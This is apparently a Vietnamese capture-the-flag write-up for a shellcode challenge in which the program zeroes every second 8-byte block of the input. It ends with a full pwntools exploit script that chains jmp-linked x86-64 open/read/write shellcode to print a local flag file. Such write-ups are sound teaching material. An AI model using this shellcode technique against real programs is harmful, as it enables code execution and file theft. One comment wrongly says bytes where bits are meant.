# Phân tích code
<img width="1037" height="547" alt="Screenshot 2026-12-17 175138" src="https://github.com/user-attachments/assets/cf0efee9-771b-4d12-af6f-26e2916b6458" />

- Chương trình cho phép mình nhập shellcode với kích thước 256 byte và sau khi nhập shellcode xong, chương trình sẽ chạy 1 vòng lặp thực thi hàm memset, nó sẽ đếm đủ 8 byte đầu sau đó xóa 8 byte kế tiếp.
- Ví dụ

1. Trước khi memset

<img width="1412" height="808" alt="Screenshot 2026-12-17 180234" src="https://github.com/user-attachments/assets/4c340285-e1e4-40da-bb6b-46b72194499f" />

2. Sau khi memset

<img width="1482" height="677" alt="Screenshot 2026-12-17 180350" src="https://github.com/user-attachments/assets/01913561-1c4e-4fed-9091-e37386ed7b74" />

- Như mình thấy, sau khi memset thì 8 byte đầu vẫn còn nhưng 8 byte sau đã thành null

3. memset lần 3

<img width="1482" height="677" alt="Screenshot 2026-12-17 180350" src="https://github.com/user-attachments/assets/28c2ebfb-70e0-424d-919c-9679d36d3c1b" />


- Vậy để khai thác, mình cần viết shellcode sao cho 8 byte đầu là các lệnh cần dùng và 8 byte sau là byte rác mà không ảnh hưởng tới shellcode hay các thanh ghi.

# Khai thác
- Khi thực thi xong 8 byte shellcode đầu, chương trình sẽ xóa 8 byte kế, và vẫn tiếp tục vào 8 byte kế vừa xóa đó để thực thi tiếp. Vậy mình cần 1 lệnh mà để nhảy sang các lệnh tiếp theo mà vẫn đảm bảo nằm trong phạm vi 8 byte.
### Disassembler web
https://defuse.ca/online-x86-assembler.htm#disassembly

- Web này sẽ giúp mình xem các lệnh dưới dạng hex byte
- Mình sẽ dùng lệnh jmp (chiếm 2 byte) để nhảy đến các lệnh tiếp theo mà mình muốn.
- Đồng thời mình sẽ dùng lệnh nop (1 byte) để làm các byte rác bị xóa hoặc để fill đủ 8 byte các lệnh
# Final Script
```
#!/usr/bin/python3
from pwn import *
context.binary = exe =ELF('./chodan',checksec=False)
p=process(exe.path)


shellcode=asm(
	'''
ins1:
	push 1734437990          //flag
	nop
	jmp ins2
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	
ins2:
	pop rbx         //đưa flag vào rbx
	push 0          //null
	pop rax         //đưa null vào rax
	nop
	nop
	jmp ins3
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	
ins3: 
	shl rax, 32        //dịch trái giá trị rax 32 byte 
	nop
	nop
	jmp ins4        
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins4:
	or rax, rbx          //nối giá trị rbx vào
	push rax             //chuỗi flag\0\0\0\0 lên Stack
	nop
	nop
	jmp ins5
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins5:
	push rsp          //đẩy địa chỉ đầu Stack lên Stack
	pop rdi            //đưa địa chỉ đầu Stack vào rdi
	push 2             //open syscall number
	pop rax            //đưa 2 vào rax
	nop
	jmp ins6
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins6:
	xor rsi, rsi      //null rsi
	xor rdx, rdx      //null rdx
	jmp ins7
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins7:
	syscall            //call open
	mov rdi, rax          //đưa con trỏ fd của rax vào rdi
	nop
	jmp ins8
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins8:
	xor rax, rax      //null rax: read syscall number
	mov rsi, rsp        //vị trí read
	jmp ins9
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins9:
	mov dl, 100        //số byte read (do rdx đang là 0 nên chỉ cần mov dl cho ít byte chiếm dụng)
	syscall            //call read
	nop
	nop
	jmp ins10
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	
ins10:
	xor rdi, rdi        //null rdi
	inc rdi                //rdi = 1: stdout
	jmp ins11
	nop
	nop
	nop
	nop
	nop
	nop
	nop
	nop

ins11:
	mov al, 1      //rax=1 write syscall number
	syscall          //call write
	


	''',arch='amd64')


p.send(shellcode)

p.interactive()
```
